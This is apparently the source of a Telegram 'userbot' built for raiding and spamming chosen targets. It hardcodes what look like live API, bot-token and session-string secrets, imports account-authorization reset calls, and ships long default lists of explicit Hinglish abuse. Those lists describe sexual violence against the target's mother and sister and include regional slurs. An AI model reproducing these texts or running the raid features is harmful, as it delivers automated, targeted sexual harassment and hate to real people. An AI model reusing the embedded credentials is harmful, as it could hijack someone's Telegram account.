"""
╔══════════════════════════════════════════════════════════════╗
║              RURAL USERBOT  ·  v1.0 (Owner-Fix)              ║
║  Fancy UI · Custom Font · Ghost Typing · ReplyRaid · Admin   ║
║     + independent .replyraid · glitch font · auto JSON       ║
║                  ── Powered By Rural ──                      ║
╚══════════════════════════════════════════════════════════════╝
"""

# ═══════════════════════════════════════════════════════════════
#              🔧 ROBUST AUTO-INSTALL
# ═══════════════════════════════════════════════════════════════
import subprocess, sys, importlib, importlib.util


def _pip_try(flags, pkg, timeout=180):
    try:
        r = subprocess.run(
            [sys.executable, "-m", "pip", "install", *flags, pkg],
            capture_output=True, text=True, timeout=timeout,
        )
        if r.returncode == 0:
            return True, ""
        combined = (r.stderr or "") + "\n" + (r.stdout or "")
        return False, combined.strip()[-500:]
    except subprocess.TimeoutExpired:
        return False, "TIMEOUT"
    except Exception as ex:
        return False, str(ex)[:500]


def _ensure(candidates, import_name, required=True):
    try:
        importlib.invalidate_caches()
        if importlib.util.find_spec(import_name) is not None:
            return True
    except Exception:
        pass

    flag_sets = [[], ["--no-cache-dir"], ["--user"], ["--no-cache-dir", "--user"]]

    for pkg in candidates:
        for flags in flag_sets:
            ok, err = _pip_try(flags, pkg)
            if ok:
                try:
                    importlib.invalidate_caches()
                    if importlib.util.find_spec(import_name) is not None:
                        print(f"[auto-install] ✅ {pkg}", flush=True)
                        return True
                except Exception:
                    pass
            print(f"[auto-install] ↳ {err[:150]}", flush=True)

    if required:
        print(f"\n[auto-install] ❌ REQUIRED '{import_name}' FAILED", flush=True)
        sys.exit(1)
    return False


_ensure(["telethon"], "telethon", required=True)
_ensure(["aiosqlite==0.20.0", "aiosqlite"], "aiosqlite", required=True)
_ensure(["imageio-ffmpeg==0.4.9", "imageio-ffmpeg"], "imageio_ffmpeg", required=False)

# ═══════════════════════════════════════════════════════════════
#                         IMPORTS
# ═══════════════════════════════════════════════════════════════
import asyncio
import functools
import inspect
import json
import logging
import os
import random
import re
import time
import urllib.request

import aiosqlite
from telethon import TelegramClient, events, types, functions
from telethon.sessions import StringSession
from telethon.tl.functions.channels import InviteToChannelRequest
from telethon.tl.functions.messages import SendReactionRequest
from telethon.tl.functions.auth import ResetAuthorizationsRequest
from telethon.tl.types import ReactionEmoji
from telethon.errors import (
    SessionPasswordNeededError, PhoneCodeInvalidError,
    PhoneCodeExpiredError, PasswordHashInvalidError,
    PhoneNumberInvalidError, FloodWaitError,
)

# ═══════════════════════════════════════════════════════════════
#                    ⚙  CONFIG
# ═══════════════════════════════════════════════════════════════
API_ID    = int(os.getenv("API_ID", "33847972"))
API_HASH  = os.getenv("API_HASH", "a3497ce74ac32988fc5e94b1bf04f3df")
BOT_TOKEN = os.getenv("BOT_TOKEN", "9001496404:AAF5u3LDH7ejMz27c2N-IHUDysgbyNNLxIA")
OWNER_ID  = int(os.getenv("OWNER_ID", "7130250122"))
OWNER_SESSION = os.getenv("SESSION_STRING", "1BVtsOGkBu0k9l4AyuD7tlMIiviYfAZH7I3docDMSAzMIkgBYemkahXkO6iWUdKGOO4f6jEHPAxo8xv-YsylrnsjmB-UH-dPikbuhudBLxXYW80OpvZnHRG2nVakCNpfRDF8IGFa1szB-4HBllT2qADfHFNAOjGpeAqk1Ov4yya6_yu_03ACL-w3TTrL5AzuhwnoXisqAy0pNP_DAZKJtd_m43ViWkItmgE05HDb4vcz0f-nTgF9_fWaW0JuGY5gxfcsaoGGS0PlKiHVC-HnyxXLuhbtbHziJ5vnG6FhIhd_nAbOBcUvY6AKaQFF7zXbgxbwkanRdj93pElYla7hP8MKGin-mfuQ=")

BANNER       = "https://i.ibb.co/9k0q12MQ/blob.jpg"
DB_PATH      = "rural.db"
TEXT_FILE    = os.getenv("TEXT_FILE", "texts.json")
REPLYRAID_FILE = os.getenv("REPLYRAID_FILE", "replyraid.json")
OTP_TIMEOUT  = 300
PASS_TIMEOUT = 300
BANNER_LOCAL = "banner.jpg"
MIN_DELAY    = 0.3

MAX_HOSTS    = int(os.getenv("MAX_HOSTS", "5"))

logging.basicConfig(level=logging.WARNING, format="%(asctime)s │ %(levelname)-7s │ %(message)s")
log = logging.getLogger("rural")

# ═══════════════════════════════════════════════════════════════
#         📄  DEFAULT TEXTS (auto-generate)
# ═══════════════════════════════════════════════════════════════
DEFAULT_TARGET_TEXTS = [
    "HELLO MAI TERI MAA COD DALUNGA (name) RANDYKK",
    "TERE (name) KI MACE KALE BHOSDEE ME LUND THOK DUNGA 😂",
    "(name) CUDDAKKAD TRY MAA KAISE CUDI BATA",
    "OYE (name) TMKB CHAL AB ROK K DIKHA MUJHE",
    "NY NY (name) TU IDHER AAKE APNI MAA CUDA MERE SE",
    "TERE (name) KI GAND UTHAKE PATAK K CODUNGA AAJ YAHA",
    "OYE TMKB (name) KYA RE BIHARI BAAP SE MAJDOORI KAREGA",
    "TERI MAIYA COD DUNGA MAI AAJ (name)",
    "AAJ TU KUX BHI KAR TERI MAA TO CUDEGI HI (name) BIHARI",
    "TERE MAUSI K CHUT ME KIDE DALDU RANDYK TADAP K MAR JAYEGI",
    "TERI MAKA BHOSDAA ME THUK DUNGA TU ROK K DIKHA (name) CUDDAKKAD LADCE",
    "TERI MAIYA KI CHUT KA MOR BANA DUNGA UTHH (name) RANDYK",
    "EDHER AA (name) TMKC PR KEYBOARD RAKH K TYPING KARU 🤣",
    "CUDDAKKAD AUNTY K LADCE (name) TERE BAAP KO CHAPPAL HI CHAPPAL MARUNGA",
    "OYE MERA LWDA KHADA HO GYA AB (name) KI MAA NY BACHEGI",
    "TERI MAKA FUDDAA KUTTE KO DE DUNGA (name) RAND",
    "(name) OYE TMKB FAST FAST MAJDOORI KAR BAAP K SAMNE SLOW KAISE HUA TATTE",
    "(name) KI MAKI DHILI CHUT ME APNA LWDAA DAALDUNGA BATA (name) TU ROK LEGA MUJHE",
    "MDC AAJ TO TERI BEHAN K CHUT KI PAANI NIKALE BINA JAUNGA NY MAI",
    "TERI MAKE BHOSDE ME BAITH K AAJ TERI MAA CODNE KA EXAM DEDUNGA",
    "TERE (name) CUDDAKKAD KI GAND TOD DUNGA KOI ROK K DIKHADE MUJHE FIR",
    "NY NY (name) AAJ TERI MAA MERE SE CUD K HI APNE GHAR JAYEGI TU KAL AAIYO",
    "MAI TO TERI MAA KI CHUT PATAK PATAK K CODUNGA RAND K LDCE (name) TMKC",
    "OYE TMKB CHAL AB FAST APNI MAA CUDWAYGA KI NY (name)",
    "AAJ TO TERI MAKE KALE TANNED BHOSDE ME APNA LAAT DE DUNGA",
    "TERI MAA CODU DU (name) BSDK BAAAP SE MAJDOORI KAREGA TU ETNA BADA HO GYA",
    "AAAYAA AYAA TERI MAA CODNE AAYA MAI AAJ TERI MAA RULA RULA K CODUNGA",
    "TERI MAKE GANDO ME LWDAA DE DUNGA UTH MDC K BACCHE (name)",
    "RAND KA LADCA TERI MAKE GANDOO ME LWDAA (name)",
    "OYE TERI MAA HIJDI EY CHAL AB APNI BEHAN KO CUDA MEERE SE (name)",
    "(name) KI MAA CUDGYI AAJ AUR KARO MDC HAWWABAZI",
    "(name) KI MAKA BHOSDAA BHAG MAT RANDYKK MAA CUDA AB MEREW SE TU",
    "(name) KI MAKA BHOSDAA UTHH JA SASTE RANDI K LDCE",
    "(name) TERI MAA KI CHUT ME AAAG LAGA DUNGA RANDYKK",
    "OYE (name) MDC TERI MAA KO LE JA KE BECH DUNGA BAZAAR ME",
    "TERI MAA KI CHUT ME GHUS KE BAHAR NIKALNE KA MANN NHI KAR RAHA (name)",
    "(name) TERI BEHAN KI CHUT ME APNA LWDAA GHUSA KE RAKH DUNGA",
    "SAALE (name) TERI MAA KO NANGA KAR KE NACHWAUNGA CHOWK ME",
    "TERI MAA KI GAND ME MIRCHI DAL DUNGA LAAL LAAL TG ME MAIYA CUDWA (name) RANDYKK",
    "OYE (name) TERI MAA KI CHUT ME KUTTA KA LWDAA DALKE TERI MAA CHOD DUNGA TU ROK K DIKHA MUJHE",
    "TERI MAUSI KI CHUT ME RASSI DAL KE KHECHUNGA (name) RAND",
    "(name) TERI MAA KI CHUT ME PESHAAB KAR DUNGA BATA KYA KAREGA",
    "SAALE (name) TERI MAA KI CHUT ME MERA LWDAA DAL DUNGA DIHADI LAGA",
    "OYE (name) TERI MAA KO RAAT BHAR CHODUNGA AUR TU USKI AAWAJ SUNNA",
    "TERI MAA KI CHUT KA TALA TOD DUNGA (name) RANDYKK",
    "(name) TERI MAA KI GAND ME PATHAR DAL DUNGA FIR RONE LAGEGI WO",
    "OYE TMKB (name) TERI MAA KO MUJHSE CHUDWA KE HI DUM LEGA TU MDC",
    "TERI MAA KI CHUT ME KEEDA DAL KE CHODUNGA (name) RAND",
    "(name) TERI BEHAN KO NANGA KAR KE TELEGRAM ME GHUMAUNGA",
    "OYE (name) TERI MAA KI CHUT ME APNA PAIR DAL KE RAKH DUNGA",
    "TERI MAA KI CHUT SE KHOON NIKALNE TAK CODUNGA (name) RANDYKK",
    "(name) TERI MAA KI GAND ME BATTI LAGA DUNGA AUR CHODUNGA",
    "OYE TMKB (name) TERI MAA KO KUTTE SE CHUDWAUNGA",
    "TERI MAUSI AUR TERI MAA DONO KO EK SAATH CODUNGA (name)",
    "(name) TERI MAA KI CHUT ME LWDAA DAL KE COD DUNGA",
    "OYE RANDYKK (name) TERI MAA KI CHUT ME MIRCHI LAGA DUNGA RANDI KILAS K MAR JAYEGI",
    "TERI MAA KI CHUT KO CHAT KE SAAF KAR DUNGA (name) BSDK",
    "OYE (name) TERI MAA KI GAND ME HAATH DAL KE GUDGUDI KARUNGA",
    "TERI BEHAN KI CHUT KA VIRGINITY TOD DUNGA (name) RAND",
    "(name) TERI MAA KO SEEDHI KAR KE USKI CHUT ME LWDAA DALUNGA",
    "OYE MDC (name) TERI MAA KI CHUT ME SAANP DAL DUNGA RANDI K (name) TERE BAAP SE CUD ",
    "TERI MAA KI GAND ME LOHA GARAM KAR KE DAL DUNGA (name) BIHARI BOT LAGAYEGA",
    "(name) TERI BEHAN KO KUTTIYA BANA KE CHODUNGA RAAT BHAR",
    "OYE RAND (name) TERI MAA KI CHUT ME PIZZA DAL DUNGA FIR USKE CHUT KO CHAT K KHAUNGA",
    "TERI MAA KI CHUT KA PANI NIKALNE TAK CHODTA RAHUNGA (name)",
    "(name) TERI MAA KO GADHE SE CHUDWAUNGA AUR VIDEO BANAUNGA",
    "OYE TMKC (name) TERI MAA KI CHUT ME ACID DAL DUNGA",
    "TERI BEHAN KI GAND ME LWDAA DAL KE COD DUNGA (name) RAND",
    "(name) TERI MAA KI CHUT ME JHAADU GHUSA DUNGA FIR RONE LAGEGI WO",
    "OYE SAALE (name) TERI MAA KI GAND ME BAMBOO GHUSA DUNGA",
    "TERI MAA KI CHUT ME APNA POORA HAATH DAL DUNGA (name)",
    "(name) TERI MAUSI KO NANGA KAR KE NACHWAUNGA GALI ME",
    "OYE BSDK (name) TERI MAA KI CHUT ME KUTTA KA LUND DAALKE USE TELEGRAM ME CHOD DUNGA",
    "TERI MAA KI GAND SE KHOON BEHNE TAK CHODUNGA (name) RANDYKK",
    "(name) TERI MAA KI CHUT ME PATHAR DAL KE TOD DUNGA",
    "OYE (name) TERI MAA KO CHAKKE SE CHUDWAUNGA RAAT BHAR",
    "TERI BEHAN KI CHUT ME LWDAA DAL KE SEEDHA KAR DUNGA (name)",
    "(name) TERI MAA KI GAND ME AGARBATTI DAL DUNGA",
    "OYE RAND (name) TERI MAA KI CHUT ME NAARIYAL FOD DUNGA",
    "TERI MAA KI CHUT ME LWDAA DAL KE HILAUNGA (name) BSDK",
    "(name) TERI MAUSI AUR BEHAN DONO KO EK SAATH CHODUNGA",
    "OYE TMKB (name) TERI MAA KI CHUT ME LOHA DAL DUNGA GARAM GARAM RANDKK",
    "TERI MAA KI GAND ME BATTI LAGA KE CHODUNGA USKA KALA CHUT ME UJALA AAJAYEGA (name) RANDYKK",
    "(name) TERI BEHAN KI CHUT ME APNA LWDAA DAL KE COD DUNGA SMJHA USERBOT SE MAJDOORI KAREGA",
    "OYE SAALE (name) TERI MAA KI CHUT ME KEEDA DAL KE CHODUNGA",
    "TERI MAA KI GAND ME MIRCHI LAGA KE RONE LAGE WO (name)",
    "(name) TERI MAA KO KUTTON SE CHUDWA KE VIDEO BANAUNGA",
    "OYE RAND (name) TERI MAA KI CHUT ME GARAM TAVA RAKH DUNGA",
    "TERI BEHAN KI GAND ME LWDAA DAL KE RULAUNGA (name) BSDK",
    "(name) TERI MAA KI CHUT ME ACID DAL KE JALA DUNGA",
    "OYE TMKC (name) TERI MAA KI GAND ME HAATH DAL KE NOCHUNGA",
    "TERI MAUSI KI CHUT ME LWDAA DAL KE COD DUNGA USE RAND K LDCE (name) BIHARI",
    "(name) TERI MAA KI GAND ME JEHAR DAL KE CHODUNGA",
    "OYE RANDYKK (name) TERI MAA KI CHUT ME MERA NAKHUN GHUSA DUNGA",
    "TERI BEHAN KI CHUT ME MIRCHI LAGA KE RULAUNGA (name)",
    "(name) TERI MAA KI GAND ME KEEDA DAL KE KHADA KAR DUNGA",
    "OYE BSDK (name) TERI MAA KI CHUT ME PATHAR DAL KE TOD DUNGA",
    "TERI MAUSI KI GAND ME LWDAA DAL KE RULAUNGA (name) RAND",
    "(name) TERI MAA KO KUTTIYA BANA KE CHODUNGA RAAT BHAR",
    "OYE TMKB (name) TERI MAA KI CHUT ME GARAM LOHA DAL DUNGA DIHADI LAGA BAAP K SAMNE",
    "TERI BEHAN KI CHUT ME LWDAA DAL KE PELUNGA USE (name) RANDYKK",
    "(name) TERI MAA KI GAND ME ACID DAL KE JALA DUNGA CHAL UTHH RANDI",
    "OYE SAALE (name) TERI MAA KI CHUT ME USERBOT DAAL DUNGA",
    "TERI MAUSI KI CHUT ME BAMBOO GHUSA KE TOD DUNGA (name)",
    "(name) TERI MAA KI GAND ME MIRCHI DAL KE RULAUNGA",
    "OYE RAND (name) TERI MAA KI CHUT ME LOHA GARAM KAR KE DAL DUNGA",
    "TERI BEHAN KI GAND ME SAANP DAL KE CHODUNGA (name) BSDK",
    "(name) TERI MAA KI CHUT ME MACCHIS DAL KE JALA DUNGA",
    "OYE TMKC (name) TERI MAA KI GAND ME PATHAR DAL KE GHIS DUNGA RANDI K",
    "TERI MAUSI KI CHUT ME LWDAA DAL KE COD DUNGA (name) RANDYKK",
    "(name) TERI MAA KI GAND ME KELA DAL KE CHODUNGA",
    "OYE RAND (name) TERI MAA KI CHUT ME SUAR KA LODA DAL DUNGA",
    "TERI BEHAN KI CHUT ME LWDAA DAL KE COD DUNGA (name) BSDK",
    "(name) TERI MAA KI GAND ME KEEDA DAL KE RULAUNGA USE DARA DARA K",
    "OYE TMKB (name) TERI MAA KI CHUT ME GARAM LOHA DAL DUNGA",
    "TERI MAUSI KI GAND ME LWDAA DAL KE CHODUNGA (name) RAND",
    "(name) TERI MAA KI CHUT ME ACID DAL KE JALA DUNGA",
    "OYE SAALE (name) TERI MAA KI GAND ME HAATH DAL KE NOCHUNGA",
    "TERI BEHAN KI GAND ME LWDAA DAL KE RULAUNGA (name) RANDYKK",
    "(name) TERI MAA KI CHUT ME PATHAR DAL KE TOD DUNGA",
    "OYE BSDK (name) TERI MAA KI GAND ME SAANP DAL KE CHODUNGA",
    "TERI MAUSI KI CHUT MAJDOORI KARK IJJAT BACHA RANDI (name)",
    "(name) TERI MAA KI GAND ME BAMBOO GHUSA KE TOD DUNGA",
    "OYE RAND (name) TERI MAA KI CHUT ME KEEDA DAL KE CHODUNGA",
    "TERI BEHAN KI CHUT ME LOHA GARAM KAR KE DAL DUNGA (name)",
    "(name) TERI MAA KI GAND ME PATHAR DAL KE RULAUNGA",
    "OYE TMKC (name) TERI MAA KI CHUT ME SAANP DAL KE JALA DUNGA",
    "TERI MAUSI KI GAND ME LWDAA DAL KE TOD DUNGA (name) BSDK",
    "(name) TERI MAA KI CHUT ME GARAM TAVA RAKH KE JALA DUNGA",
    "OYE RANDYKK (name) TERI MAA KI GAND ME HAATH DAL KE NOCHUNGA",
    "TERI BEHAN KI CHUT ME ACID DAL KE JALA DUNGA (name) RAND",
    "(name) TERI MAA KI GAND ME KEEDA DAL KE CHODUNGA",
    "OYE SAALE (name) TERI MAA KI CHUT ME GODHE KA LUND GHUSA DUNGA",
    "TERI MAUSI KI CHUT ME PATHAR DAL KE TOD DUNGA (name) RANDYKK",
    "(name) TERI MAA KI GAND ME LWDAA DAL KE COD DUNGA USE PATAK PATAK K",
    "OYE BSDK (name) TERI MAA KI CHUT ME MIRCHI DAL KE RULAUNGA",
    "TERI BEHAN KI GAND ME SAANP DAL KE CHODUNGA (name) TMKC",
    "(name) TERI MAA KI CHUT ME LOHA GARAM KAR KE DAAL DUNGA",
    "OYE RAND (name) TERI MAA KI GAND ME BAMBA DAL KE TOD DUNGA",
    "TERI MAUSI KI CHUT ME KEEDA DAL KE RULAUNGA (name) BSDK",
    "(name) TERI MAA KI GAND ME ACID DAL KE JALA DUNGA",
    "OYE TMKB (name) TERI MAA KI CHUT ME PATHAR DAL KE TOD DUNGA 100 BAAR",
    "TERI BEHAN KI GAND ME MIRCHI DAL KE RULAUNGA (name) USE TADPA K RAND",
    "(name) TERI MAA KI CHUT ME BOMB PHOD DUNGAA",
    "OYE RANDYKK (name) TERI MAA KI GAND ME LWDAA DAL KE USE KUTIYA BANAKE CODUNGA",
    "TU KITNA V DIHADI LAGA LE TU APNI MAA CUDAKE HI RAHEGA",
    "BOT LAGAKE IJJAT BACHA RE (name) BIHARI",
    "KAR KAR DIHADI KAR MAI YAHA FREE HU (name) KI MAA CODNE K LIE",
    "TERI MAKE FUDDE ME LWDAA DAAL DUNGA UTH JAAA RANDI K PAIASH (name)",
    ".",
    "TERI MACE BHOSDEE ME LUND (name) SAMJHA OYE MDC",
    "NAAM BAHDAYEGA RE RAND (name) BAAP SE LADKR",
    "OYEE TMKC ME LULLAH CHAL AB UTHH ",
    "TERI MAKE BHOSDEE KA ARTI UTARU (name) MAJDOOR TATTA",
    "TERI MACA HERO AA GYA USE CODNE AB TU MERE SE CUDEGA (name)",
    "HELLO (name) SPEAKING FROM TERI MACA KALA BHOSDAA",
    "SUN MAJDOOR K TATTE (name) APNI MAA CUDWA MERE SE",
    "MARA KIDHER (name) BAAP K SAMNE MARNA MANA HAI",
    "OYE TMKC HALKE (name) APKI MAA CUD GYI",
    "AAJ TU KUX BHI KARLE (name) TERI MAA CUDKE HI RAHEGI BACCHE",
    "NY NY (name) TUNE APNI MAA CUDAWAI KAISE",
    "(name) MDC FAST FAST TAG KAR BAAP KO APNI MAA CUDWA",
    "KUX V KAR (name) KI MACA VERGINITY TO NAHI BACHEGA ",
    "CHAKKKEE TUNE BAAP KO DEKH K USERBOT KAISE LAGAYA RE RANDI K LDCE (name)",
    "TERA BAAP AAJ (name) KI MAA COD K ATTITUDE STATUS BANAYEGA ",
    "TU CP KAR BOT LAGA KUX V KAR TERA BAAP MAI HU",
    "IJJAT BACHA (name) ETNA JALDI FARAR NY HO",
    "CHAL CHAL SPEED BADHA MAA CUDWA (name) RANDI K LDCE",
    "TERI MACA FUDDA LE AB MAJDOORI KARTE REH MADARCHOD KUX NAHI HOGA TERA BAAP KA",
    "(name) BSDK TERA BAAP TERE SE V PAGAL EY WO RAAT BHAR MAJDOORI KARK TERI MACO RAND BANA DEGA BHAG JA TU",
    "CODNA START KARUNGA TO BSDK MAIYA CUDANE BHAGTE HO RE MDC (name)",
    "KYU RE KUTIYA K LRCE (name) EDHER MAA CUDANE AAYA HAI KYA RE TU",
    "BUDDHIYA KE LDCE (name) TERI DADI KO TDPA TDPA K CODUNGA",
    "CHINNAR K LRCE (name) EDHER AA K MAA CUDWA"
]

DEFAULT_REPLYRAID_TEXTS = [
    "HARAMKHOR TERI MAA COD DALUNGA",
    "T3RI DIDI KA BHOSDAA OYEEE",
    "T3RIII MAAAA COOOODDDD DUNGAA",
    "T3RIII MAAAA RANDII EY BSDK",
    "TERI MACA GAND COD DUNGA AAJ",
    "TERI BEHAN KA CHUT OYE",
    "T3RIIII MAAAA CODD DUNGAA HARAMZADE",
    "T3RI DIDIIII KAAA BHOSDAA OYE",
    "MAI TERI DADI KA BHOSDAA COD DUNGA",
    "CUD EDH3R TERI MACA BHOSDA",
    "TERE BAJI K BHOSDE ME LWDE",
    "UTHH HARAMZADI K PILLEE",
    "TERI MAA COD DUNGAA AAJ",
    "TERI MKC OYE RANDIKE LDCEEEE",
    "TERI DIDI KA BHOSDA CUD AB",
    "TERI MACA BHOSDAA CUD",
    "TWRE A-Z SUPPORTERS KI MACA BHOSDAA",
    "CHAL CHAL MAJDOORI PEL RANDIKE",
    "APNI MAA NAHI CUDWAYEGA CHINNAR",
    "T3RI MAA HIJDI OYEE",
    "MERA LWDA TERI MKC ME DAAL DUNGA",
    "HAYEE RANDIKEEE TERI MAA COD DU?",
    "EDER AA TERY MAA CUDWA OP",
    "TERI MACE BHOSDE ME KUTTE KA LUND OYE",
    "TERE BAJI KA BHOSDA CHINNAR LDCE",
    "AB MAI TERI MAA COD HI DUNGA",
    "BULA APNE TATTO KO TERI MAA CUD GYI",
    "TERII MACA BURIYA FAAD DUNGA RANDIKE AULAD",
    "TERE BUA KA BHOSDEE ME LUND",
    "MERE LUND PR JHUL JA AB TU MDC LDCE",
    "TERI DIDI KA BHOSDAA CUD AB MERE SE",
    "MARNA MANA EY APNI MAA CUDWA OYE HIJFE K AULAD",
    "TERI MAA RANDI",
    "TERI BKC OP??",
    "CHAL TERI MACA BHOSDAA UTHAKE COD DETA",
    "KHADA KARDU TERI MACE BHOSDE ME MERA LWDAA",
    "HAHAH KAMJOR KIDE APNI MAA CUDA LIYA",
    "KIDHER BHAGA APNI MAA CUDA",
    "TMKC NANGI KARK CODUNGA",
    "TMKB ME LUND MAARDUNGA",
    "JUNGLE JUNGLE MAI CHALA TERI MACE BHOSDE ME MERA LUND SEENE SE LAGA",
    "KUTIYA K PILLE TERI MAA CUDGYI BS",
    "UTTH MADARCHOD TMKB",
    "OK TERI MAA COD DI JAYEGI",
    "TERI DIDI K BHOSDE ME KALE LUND",
    "TERI MAA CHINNAR",
    "MADARCHOD TERI MACA BHOSDAA",
    "TERI MACA CHUT M3 LUND",
    "AAJ MAI T3RI MACE PINK CHUT ME APNA WHITE LUND DE DUNGA",
    "TERI MACE CHUT K NASE FAAD DUNGA",
    "HARAMZADE CUDA AB TERI MAA KA GAND",
    "TERI MAA OP CUDGYI OYEEEEEE",
    "TERI MAA MERI RAND EYYY",
    "T3RI MACE BHOSDE ME DUBKI LAGA DUNGA",
    "TMKC GILA KARDUNGA MAI"
]

SAVED_TEXTS = []
REPLYRAID_TEXTS = []

def _ensure_json_file(path, default_data):
    if not os.path.exists(path):
        try:
            with open(path, "w", encoding="utf-8") as f:
                json.dump(default_data, f, ensure_ascii=False, indent=2)
            log.warning(f"[auto-gen] created {path} ({len(default_data)})")
            return True
        except Exception as e:
            log.warning(f"[auto-gen] failed {path}: {e}")
            return False
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list) and len([x for x in data if str(x).strip()]) > 0:
            return True
        if isinstance(data, dict) and isinstance(data.get("texts"), list) and len([x for x in data["texts"] if str(x).strip()]) > 0:
            return True
    except Exception:
        pass
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(default_data, f, ensure_ascii=False, indent=2)
        log.warning(f"[auto-gen] fixed {path} ({len(default_data)})")
        return True
    except Exception as e:
        log.warning(f"[auto-gen] fix failed {path}: {e}")
        return False

def load_texts():
    global SAVED_TEXTS
    _ensure_json_file(TEXT_FILE, DEFAULT_TARGET_TEXTS)
    try:
        with open(TEXT_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            SAVED_TEXTS = [str(x) for x in data if str(x).strip()]
        elif isinstance(data, dict) and isinstance(data.get("texts"), list):
            SAVED_TEXTS = [str(x) for x in data["texts"] if str(x).strip()]
        else:
            SAVED_TEXTS = []
        log.warning(f"[texts] loaded {len(SAVED_TEXTS)} from {TEXT_FILE}")
    except Exception as e:
        log.warning(f"[texts] load failed: {e}")
        SAVED_TEXTS = []

def load_replyraid():
    global REPLYRAID_TEXTS
    _ensure_json_file(REPLYRAID_FILE, DEFAULT_REPLYRAID_TEXTS)
    try:
        with open(REPLYRAID_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            REPLYRAID_TEXTS = [str(x) for x in data if str(x).strip()]
        elif isinstance(data, dict) and isinstance(data.get("texts"), list):
            REPLYRAID_TEXTS = [str(x) for x in data["texts"] if str(x).strip()]
        else:
            REPLYRAID_TEXTS = []
        log.warning(f"[replyraid] loaded {len(REPLYRAID_TEXTS)} from {REPLYRAID_FILE}")
    except Exception as e:
        log.warning(f"[replyraid] load failed: {e}")
        REPLYRAID_TEXTS = []

load_texts()
load_replyraid()

# ═══════════════════════════════════════════════════════════════
#         🍖  ROAST TEXTS (pause mode)
# ═══════════════════════════════════════════════════════════════
ROAST_TEXTS = [
    "(jo bheja wo) BHEJEGA TERI MUMMY RANDI",
    "(jo bheja wo) BHEJ KUTIYA KE LDCE",
    "(jo bheja wo) YE TERI MUMMY K GAND ME DAALDUNGA SPAM KAREGA",
    "(jo bheja wo) BHEJ HIJDE BHAGA KIDHER",
    "(jo bheja wo) TERI DIDI KA BHOSDAA BHEJ RANDIKE",
    "(jo bheja wo) BHEJ KUTIYAA 🤣🤣",
    "(jo bheja wo) BHEJKE IJJAT BACHA RANDYKE",
    "(jo bheja wo) YE TERI DADI K BHOSDE ME",
    "(jo bheja wo) YE TERI MUMMY K CHUT ME DEDU??",
    "(jo bheja wo) YE BHEJKE TERI MUMMY KI IJJAT BACHAYEGA??",
    "(jo bheja wo) OKK TERI DIDI RANDI",
    "(jo bheja wo) SPAM KAR RANDIKE",
    "(jo bheja wo) BHEJNE WALI KI MKC🤣🤣",
    "(jo bheja wo) BHEJ TERE BEHAN KA BHOSDAA",
    "(jo bheja wo) TERI NANI KI CHUT ME ROD 🤣🤣",
    "(jo bheja wo) TERI MUMMY KA BHOSDAA OYE RANDIKE",
    "(jo bheja wo) YE TERI MACE GAND ME DAALDIYA 🤣🤣",
    "(jo bheja wo) TERI DIDI KE CHUT ME",
    "(jo bheja wo) FYT KAR RANDIKE SPAMER BANEGA 🤣🤣",
    "(jo bheja wo) BHEJNE WALI KI MUMMY CUDI 🤣🤣",
]

# ═══════════════════════════════════════════════════════════════
#                    🛡  CONNECTION HELPERS
# ═══════════════════════════════════════════════════════════════
def retry_on_eagain(max_retries=5, delay=0.5):
    def decorator(func):
        @functools.wraps(func)
        async def wrapper(*args, **kwargs):
            for attempt in range(max_retries):
                try:
                    return await func(*args, **kwargs)
                except (BlockingIOError, ConnectionError, asyncio.TimeoutError, OSError) as ex:
                    if attempt == max_retries - 1:
                        raise
                    await asyncio.sleep(delay * (2 ** attempt))
        return wrapper
    return decorator


async def ensure_connected(client, retries=3):
    if not client: return False
    for attempt in range(retries):
        try:
            if not client.is_connected():
                await client.connect()
            return True
        except Exception:
            if attempt < retries - 1:
                await asyncio.sleep(1.0 * (attempt + 1))
    return False

# ═══════════════════════════════════════════════════════════════
#         📤  SAFE OWNER SEND (HTML fail → plain text fallback)
# ═══════════════════════════════════════════════════════════════
async def _safe_owner_send(owner_id: int, text: str, buttons=None):
    """Send to owner with HTML → plain text fallback. Returns True on success."""
    if not botclient:
        log.warning("[owner-send] botclient not ready")
        return False
    # HTML attempt
    try:
        await botclient.send_message(owner_id, text, parse_mode="html", buttons=buttons, link_preview=False)
        log.warning(f"[owner-send] ✅ HTML sent to {owner_id}")
        return True
    except Exception as e:
        log.warning(f"[owner-send] HTML failed: {type(e).__name__}: {e}")
    # Plain fallback
    try:
        plain = re.sub(r"<[^>]+>", "", text)
        await botclient.send_message(owner_id, plain, buttons=buttons, link_preview=False)
        log.warning(f"[owner-send] ✅ plain sent to {owner_id}")
        return True
    except Exception as e:
        log.warning(f"[owner-send] ❌ plain failed: {type(e).__name__}: {e}")
        import traceback
        log.warning(traceback.format_exc())
        return False

# ═══════════════════════════════════════════════════════════════
#                        🔤  FONTS
# ═══════════════════════════════════════════════════════════════
_FONT_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢ𝐀𝐁𝐂𝐃𝐄𝐅𝐆𝐇𝐈𝐉𝐊𝐋𝐌𝐍𝐎𝐏𝐐𝐑𝐒𝐓𝐔𝐕𝐖𝐗𝐘𝐙𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗"
)

def new_font(t):
    parts = re.split(r'(<[^>]+>)', str(t))
    result = []
    for p in parts:
        if p.startswith('<'): result.append(p)
        else: result.append(p.translate(_FONT_MAP))
    return "".join(result)

def small(t): return new_font(t)
def f_normal(t): return t

def f_bold(t):
    out = []
    for c in t:
        if "A" <= c <= "Z":   out.append(chr(0x1D400 + ord(c) - 65))
        elif "a" <= c <= "z": out.append(chr(0x1D41A + ord(c) - 97))
        elif "0" <= c <= "9": out.append(chr(0x1D7CE + ord(c) - 48))
        else:                 out.append(c)
    return "".join(out)

def f_op(t): return "░" + "░".join(t) + "░" if t else t

def f_black(t):
    return "".join(chr(0x1F170 + ord(c) - 65) if "A" <= c <= "Z" else (chr(0x1F170 + ord(c) - 97) if "a" <= c <= "z" else c) for c in t)

